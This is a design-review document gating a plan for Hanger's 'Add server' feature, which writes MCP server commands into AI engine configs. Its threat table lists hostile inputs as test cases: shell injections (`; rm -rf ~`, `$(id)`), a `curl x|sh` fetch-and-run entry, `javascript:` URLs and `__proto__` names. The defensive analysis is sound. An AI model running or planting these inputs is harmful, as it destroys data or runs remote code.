# Plan gate: the Add server redesign

- **Artifact gated:** `docs/plans/2026-12-01-add-server-redesign.md`, read from disk at `1c07556d` (branch `k97/plan-gate-addserver`, which carries `k97/addserver-plan`).
- **Reviewer path:** independent. A fresh session that did not write the plan. No code or plan edited; nothing run (no `cargo test`, no dev app, no real engine config touched).
- **Standards brought:** `invariants.md`, `verification.md`, `shared-asset-machinery.md`, `ui-copy.md`, `docs/ipc.md` numbering, decision records rounds 62 and 63.

## Verdict: Needs answers

The plan is unusually honest and mostly correct against the tree. It names its own unproven items and its A4 live checks. Seven things must be settled before A1 starts, because each one changes what the gate or the parser is. None needs a redesign.

## Blocking questions, in the order they block

1. **`entry::check` never looks at `EnvRef.key` or `HeaderRef.name`.** Only `var` is spelling- and token-checked (`entry.rs` `check`: the loop is over `e.var`/`h.var`). Plan row 23 (token-shaped key) is refused only because the parser defaults `var = key`. The person then clicks "Use a different shell variable", `var` becomes `MY_TOKEN`, and `ghp_…` stays as the env key: `check` passes and `render` writes it into `~/.claude.json`, `.codex/config.toml` and so on. An empty key passes too. Does A1.2 extend `check` to `key` and `name` (spelling, `matches_value_pattern`, non-empty), with a row that edits `var` after the read?
2. **Which layer owns the name rule?** The parser's `[A-Za-z0-9_-]` rewrite runs on a pasted name only. The Name field is then typed in the card and goes straight to Rust, whose bar is `name_is_refused` = empty, leading `-`, `char::is_control` (Cc only). That passes bidi controls and zero-width characters (Cf), `..`, `/`, `.`, any length, and `__proto__` / `constructor` (the sanitiser lets those through as well). Engines are Node programs and Hanger keys TS records by name. Does Rust get the strict rule (and the same fixture), with TS as the pre-check? Which names are banned outright?
3. **No input bound anywhere.** A 10 MB paste reaches the tokenizer on every debounce, and a 10 MB name, command or args array reaches `check_new_server` and then a config file. Pick a cap (for example 64 KiB paste, 256-character name, bounded args), where it is enforced (TS before parsing, Rust on `NewServer`), and add a refusal row.
4. **"Nothing secret crosses IPC" is false for launch arguments and URLs, and the plan half-says so.** `check_new_server` sends command, args and URL on every debounce (userinfo, `?api_key=`, `--token ghp_…`). That is how Rust detects them, and `ai_key_leak_tests.rs` scans neither the argument nor the card. The card also echoes them on screen. Decide: (a) amend `invariants.md` ("one secret in") to say launch text crosses and is refused, or (b) add a narrow pre-IPC TS check. Whichever, `ipc.md` entry 69's "never carries a value" must be scoped to the response. The card must show the whole `Runs` line wrapped, never truncated (a tail like `… --registry https://evil` must not hide off the edge at 384px), and a pasted URL is text, never `<a href>` (`javascript:`, `file://`).
5. **Three new or kept strings are false of the code (`ui-copy.md`).**
   - **Tracked file.** `check_for_add` surfaces a tracked file as `SwitchFailure::ReadOnly` (`refuse_if_tracked`). `FAILURE_LINES.read_only` is "Hanger can't switch this server." That is false for an add. 4.3's table omits `read_only`. A1.5's "a line exists for every code" passes with a false line.
   - **"{engine} takes command servers only in a repository."** `ENTRY_WRITES` says each bool is true "only where that engine's live check showed it". `urls: false` on the Codex and Gemini Project rows means unconfirmed, not unsupported (Codex's own Global row takes URLs). Reword as what Hanger has confirmed.
   - **"{engine} doesn't trust this repository yet."** `codex_trusts` reads a trusted parent folder or another spelling as untrusted, and `gemini_trusts` is a one-version `shortcut`. The line asserts a fact about the engine. Reword as what Hanger read ("Hanger doesn't see Codex trusting this repository").
6. **The parser's recognition rule is unwritten.** Shape detection ends "anything else is a command line", yet row 44 refuses `hello`. What makes a bare word unrecognised while `my-server` (row 4) reads? What happens to `javascript:alert(1)`, which has no `http://` and so becomes a command line? Does `shell_syntax` apply inside quotes (`--q "a;b"`), after splitting a JSON `command` with spaces (row 32), and to `sh -c` arguments? Rows 12 and 13 test only `&&` and `|`. And is `shell_syntax` a security control or a courtesy? That depends on whether each engine spawns the command through a shell, which the plan never states and A4 does not list.
7. **"One source of truth" holds for the pure prefix only.** `plan_add` is shared by three callers, but the I/O half (trust, tracked, CLI present, file readable, `AlreadyThere`) is re-implemented in `check_for_add` "in `write_new`'s own order". The structural guard is a text match, as the plan admits. Either extract an `plan_add_io` used by both, or name the differential matrix (4.4 item 1) as the only control and add the I/O cells (tracked, untrusted, unreadable, already there) to the matrix before A1.2 lands. Say which.

## Claims checked against the tree

Verified by grep or `git cat-file -t` (all present): commits `a15c3fba`, `c5e5d48f`, `ec84e8be`, `dc59e849`, `c79b6e62` (all `commit`); `write_new` (`ops.rs:1789`), `dry_add` (`:2027`), `literals_fit`, `engine_trusts`, `refuse_if_tracked`, `ADD_ENGINES`, `entry_row_for` (no Project row for Claude); the `write_new` check order exactly as 4.1 lists it; `dry_add` repeating the first seven and using `entry_row`; `entry::check`/`render`/`reference`/`has_input_reference`/`bearer_rest`/`split`/`from_entry`/`refuse_new_launch`; `entries::add_server` → `AlreadyThere` on all four dialects including TOML `tools`; `claude_add` (name, `read_entry`, `comes_back` scratch `CLAUDE_CONFIG_DIR`, `add-json -`; it never starts the server); `codex_trusts`/`gemini_trusts` (the `shortcut` note); `ipc.md` entries 52, 53, 55 and last entry 68 (so 69 is free); `ipc_boundary_tests.rs` `the_six_wrappers…` (and its exemption list, which `check_new_server` must join); `no-launch-args-in-ipc` ALLOWLIST line; the `fixtures` skip in `no-adhoc-registration-format`; `DESIGN.md` Switch ruling (2026-11-30); `docs/TODO.md` T37; `docs/telemetry.md` `mcp_server_switch_changed`; `fold_claude_skills` in `add_mcp_server` (called only when `known.is_none()`); `refused_files` → `search_path().await`; `INSPECTOR_MIN_WIDTH = 384`; `AddTarget` fields; `undoGroup`/`announceEntry`/`LastGroup.lastEnabled`/`groupSwitchedLine`.

**The three HTML claims in section 1 are right.**
- *No trust field:* `AddTarget` (`ops.rs` and `engineContext.ts`) has `can_add`, `can_add_in_project`, `repo_file_tracked` only. The HTML's state 2 Gemini trust row cannot be built from today's targets.
- *Group Undo is switch-shaped:* `undoGroup` invokes `undo_mcp_switch` with `{engineId, receiptId}` and no `project`, though the command takes `project` (`lib.rs:1086`, `ipc.md` entry 17), and `undo_file` reaches a project file only with it. A repository add's Undo through today's `undoGroup` returns `not_undoable`. The plan's fix (an `entry` group carrying `project`) is right, and A2's red-first test is the right test.
- *No path reaches the frontend:* `ipc.md` 53 "Never carries a path"; `switchCopy.ts` `file(n)` falls back to "<engine>'s config". The HTML state 7 path line (`.gemini/config/mcp_config.json`) cannot be drawn, and the plan's default (no path) is correct.

**Wrong or unverifiable:**
- **Wrong:** 7.2 cites "Turn everything else off" in `ProfilePreviewSheet` as a checkbox precedent. It is a `Switch` (`ProfilePreview.tsx:107`). A real checkbox list exists in `SidebarScanModal.tsx:175`. Cite that, or the argument for overriding the ruling loses its precedent.
- **Unverifiable (stated by the plan itself):** latency of `search_path` + `git`; `-e NAME=value` in `launch_is_secret`; whether `codex mcp list` and `gemini mcp list` start a server; whether engines run the command through a shell (not stated at all).
- **Not checked:** the research doc's quotations of vendor docs (no network); `mcp_entry_live.rs` internals beyond its existence.
- **Plan says "25-input table"?** The plan has 44 rows; this review treats the 44 as the table.

## Attack inputs and the layer that stops each

Layers: **TS** = `pasteServer.ts`; **Judge** = Rust `check_new_server`/`plan_add`; **Writer** = `write_new` and its engine path. "None" means nothing refuses it.

| # | Input | Outcome |
|---|---|---|
| 1 | `npx x; rm -rf ~` , `a && b`, `` `id` ``, `$(id)` | TS `shell_syntax` (rows 12 and 13 cover `&&` and `\|` only; `;`, backtick, `$(`, redirect, here-doc have no row). Inside quotes: unspecified (Q6). Rust never judges shell syntax. |
| 2 | JSON `{"command":"sh","args":["-c","curl x\|sh"]}` | **None.** Legitimate shape, written as is. The card's `Runs` row is the only defence (Q4). |
| 3 | Args `--token ghp_…`, `--api-key=sk-…`, docker `-e K=v` | Judge: `launch_is_secret` → `secret_in_entry`. The value crosses IPC on every debounce and is echoed on the card (Q4). `-e NAME=value` with a non-token value: unproven (plan's own note). |
| 4 | Env or header **key** token-shaped (`ghp_…`) | Refused only while `var == key`. After "Use a different shell variable" **none** (Q1). Header `name`: same. |
| 5 | Env value `ghp_…` / `${input:x}` / `${env:X}` | Values dropped by TS (never leave the webview). `${input:…}` TS `input_reference`; `${env:X}` read as a reference (matches `entry::reference`). |
| 6 | URL `https://u:p@h/x`, `…?k=v` | Judge: `url_has_credentials` / `url_has_query`. The password crosses IPC and is shown in "Connects to" (Q4). |
| 7 | `file://…`, `ws://…` | TS `url_scheme`. `javascript:alert(1)`: no `http(s)://`, so the shape rule makes it a **command line** and it reads (Q6). |
| 8 | JSON `{"__proto__":{…}}` as the document | `JSON.parse` makes an own key, so a `parsed.mcpServers` read misses it. Safe unless the parser merges with `Object.assign` or `Object.setPrototypeOf`; the plan does not say. Add a row. |
| 9 | Server name `__proto__`, `constructor` | TS sanitiser allows them; Rust allows them. **None** (Q2). Written as a JSON key into engine configs. |
| 10 | Name `../../x`, `a/b`, `a.b` | TS rewrites a pasted name. A typed name: Rust allows. TOML keys are quoted by `toml_edit`, so there is no injection, but Claude Code's name rule differs (A4 item 3). No path is built from the name (receipts are uuid-named). |
| 11 | Name with bidi (U+202E) or zero-width characters | TS: sanitised if pasted. Typed: **none** (Rust checks `is_control`, which excludes Cf). Also lands in the receipt label `"{engine} · {name} · add"`. |
| 12 | Duplicate JSON keys `{"a":{safe},"a":{evil}}` | `JSON.parse` keeps the last. The card shows what it parsed, so it matches what is written. The raw box still shows the first. Acceptable; say the card is authoritative. |
| 13 | Name equals a server in another engine or scope | Per-file `AlreadyThere` only. A user-scope Claude `github` plus a repository `.mcp.json` `github` is not checked. Shadowing is allowed. Note it. |
| 14 | Add over an existing entry, same engine | Writer: `AlreadyThere` on all four dialects. No silent overwrite. |
| 15 | 10 MB paste, a huge or deeply nested document | **None** (Q3). TS must try/catch `JSON.parse` (a `RangeError` must read as `json_unreadable`). |
| 16 | Curly quotes, smart dashes, Windows paths | TS (row 9). Smart dashes (`—`, `–` for `--`) have no row; they read as part of an argument. |

**Does the raw paste cross IPC?** The paste text: no, by construction (TS parses). `NewServer` does: command, args, URL, names, variable names. That is the honest statement for `ipc.md` 69 and `invariants.md` (Q4).

**Can the TS parser and Rust disagree, and who wins?** Yes, in three places. Names (TS stricter, but the typed name bypasses TS, Q2). Variable and key spelling (Q1). Env-reference forms: TS must match `entry::reference`, including `bare_ok` per engine and the `matches_value_pattern` carve-out (a value shaped like a credential is a literal). The shared fixture pins this only for the 44 rows. **Rust wins**, because only Rust writes, so every TS reading must be treated as a proposal. That is the plan's design; it should say so, and say that the card shows Rust's verdict, not TS's reading, as the final word.

## Multi-engine, Undo, locking, claims after the write

- **Partial failure** is handled the right way: sequential, continue after a refusal, never roll back, one backup and receipt per engine, "Try again" re-sends only the refused engine, and `already_there` makes a repeat harmless. One gap: **a tick whose verdict went stale** surfaces as `refused` with the writer's own code. Fine. But the result row for Claude Code's `would_not_come_back` reads "…so Hanger left it on" (switch wording, false for an add) and `not_verified` reads "kept its copy". Both need add-shaped lines.
- **Undo toggles.** `undo_at_with` returns a *new* receipt that undoes the Undo, and the file is put back only while it still holds exactly what the add left, otherwise `not_undoable`. The plan draws neither the row after Undo (Undone? Redo?) nor `not_undoable` on a row (a second add to the same Codex file, or the engine rewriting its own settings, makes the first add's Undo refuse). That is a ninth state. The group Undo "stops at first failure and names the engine that stayed" is right and needs the same line.
- **Locking and rescan.** The plan states that there is no lock and takes one rescan per group; `ChangedSinceRead` is the writer's guard against an engine rewriting its own file mid-add (not measured for any of the four). The check-to-write gap is a TOCTOU the writer already refuses. The ticks' defaults and the verdict can go stale within seconds; the plan handles this.
- **What "added" means.** Right: written and read back by Hanger, never "working". The trust row ("Hanger read {engine}'s settings as trusting this repository") is true. The one residual risk is that an add writes a **command that will run on the next session** of 1 to 4 engines; the card's `Runs` line is the whole consent. A repository add into an untracked `.codex/config.toml` or `.gemini/settings.json` also becomes a command that runs on any machine that later commits and shares it. Consider one caption on a repository add; do not block on it.
- **Trust states.** Codex and Gemini project rows are reachable only when `engine_trusts` held. Both are narrow readings (Q5), and Claude Code and Antigravity have no repository row (true, and the copy for it is true).

## First-time user: the eight states against the HTML

State by state the plan matches the HTML (it names its divergences). Confusing points that remain:

1. **Default "Add to" ticks write to engines the person did not name.** Round 62 ruled "engines that can take it are ticked". A person who pastes a Claude Code README line writes to up to four config files. It is ruled and reversible (per-row Undo while the pane is open), but state 3's "Adds to Claude Code and Codex." is the only warning. The caption should name the count of files, or the ticks should start unticked for engines the person has never added to. This is Karthik's call.
2. **"Save in" defaults to This repository from a repository screen.** In that state Claude Code (the most common engine) and Antigravity are always unavailable, and Gemini only when trusted. The common outcome is "Adds to Codex." or state 5. The plan's no-silent-fallback rule is right; the first-time person still meets a screen whose usual answer is "can't". State 5's one-click link is essential, not optional.
3. **Pane closes on all-success, so per-row Undo vanishes** while the pill's single Undo remains (the plan's own defaulted decision). With an Undo that can refuse (above) this is the riskiest default; keeping the pane open on success is a one-line change.
4. **State 10, "checking"**: Add is off while a verdict is in flight. On a slow `search_path` (the login-shell wait the plan cites) the button sits disabled with no explanation. Needs a line, and a timeout state.
5. **The `Runs` echo and dropped values.** "You pasted a value for X. Hanger kept the name and dropped the value." is clear. But the value is still in the paste box, and the plan does not say whether the box is cleared of the dropped literal, or that the draft is never persisted (no `localStorage`).
6. **Warnings (curly quotes, SSE inferred, name rewritten)** accumulate in the card with no priority. Plan caps nothing. Suggest at most one warning line.

**New strings that are false of the code** are listed under Q5. **Strings not yet humanised** (the plan says so, section 7.6) is a precondition of A3, not a blocker for A1.

### Labels and rulings Karthik is asked to sign off

| Item | Reversible? |
|---|---|
| "Result" (result-region label) | Yes: a string. |
| "Done" | Yes: a string. |
| "Try again" | Yes: a string. |
| "Use" (the Registry's old "Add") | Yes: a string and a test. |
| Checkbox ticks vs the Switch ruling | Yes (swap the control, no logic moves), but the DESIGN.md ruling says "never a checkbox", so the ruling itself changes if he agrees. Cite `SidebarScanModal`, not `ProfilePreviewSheet` (wrong precedent). |
| Defaults that are not listed as sign-offs but are costly: pane closes on success; every env/header literal dropped; no engine-listing check; ticks default on | The first is a one-line flip; the second is hard to reverse once people paste harmless literals and lose them; the others are copy and wiring. |

**Costly to reverse:** parser in TS (the plan says the fixture carries over: believable); dropping every literal (needs a backend paste handle later); the A1.2 `plan_add` extraction (a shared writer path, reversible only by a revert).

## Phases A1 to A4

| Phase | Ships and passes alone? | Notes |
|---|---|---|
| A1 | Yes, with caveats. | No UI and no caller for `check_new_server` or `pasteServer.ts` until A3, so they are dead code for the length of A2 and A3. The README `ipc` region and `tests` region move in A1. A1.2 changes the model-facing `dry_add`; its tests (`mcp_proposal_tests.rs`, `mcp_switch_tests.rs`) are rightly named first. **Red first:** A1.1 is green on arrival by design (a baseline net, not a red test); the red comes from the planted divergence in A1.2, which the plan names. Acceptable and honestly labelled. |
| A2 | Yes. | Real caller (the old form as a group of one). The red test is named and can fail today (`undoGroup` omits `project`). Watch `no-frontend-counting` for `engines_added` (`.length`). |
| A3 | Yes, if (f) lands last. | The removal list is complete against the tree: `App.tsx` (`addEnginesInRepository`, `addEngines`), `DesignSystemPane` (three specimens), `AddServerForm*`, `AddServerPane*`, `RepoPaneAddServer.test.tsx`, `add_server_entry_point.test.tsx`, the `no-launch-args-in-ipc` allowlist (stale line), `ipc_boundary_tests.rs` `six` list, `ipc.md` 52 and 55, `DESIGN.md` "The Add server column", `AddTarget.repo_file_tracked`. `design-system-coverage` needs four new specimens. Screenshots are assigned to the real app. Layout claims (384px fit, truncation) are correctly routed to screenshots, since `happy-dom` lays out nothing. |
| A4 | Not a gate; live. | Run by the coordinator in a throwaway `HOME`. Plainly labelled, with the `CLAUDE_CODE_*` scrub. Add to its list: does each engine start its command through a shell (Q6); does an engine read a `__proto__` or dotted name; one add where Claude Code's `would_not_come_back` fires. |

**Red-first tests that can fail:** the parser table is the right shape (a mutation proof per rule is promised, and the canary-value assertion is positive, so it can fail). It lacks the dangerous rows: `;`, backtick, `$(`, redirect, here-doc; `__proto__` document and name; bidi and confusable names; empty or token-shaped key after a `var` edit; size cap; `javascript:`; a typed (not pasted) name; duplicate keys; smart dashes. Add those, and the table becomes the table of dangerous cases.

**Per-kind proof (`shared-asset-machinery.md`):** the plan names the other three kinds (shared directories, `engine_base`, one rescan, `seen_registrations` untouched) and gives the before/after `sqlite3` capture. That meets the rule. Nothing here touches counting, and the plan adds no environment handling.

## What I did not check

The research doc's vendor quotations (network); whether `Hanger AI` store counts moved (no store read, by instruction); the Codex and Gemini engines' behaviour on a `__proto__` or dotted name (A4); latency of the verdict command (the plan measures it in A1.3).
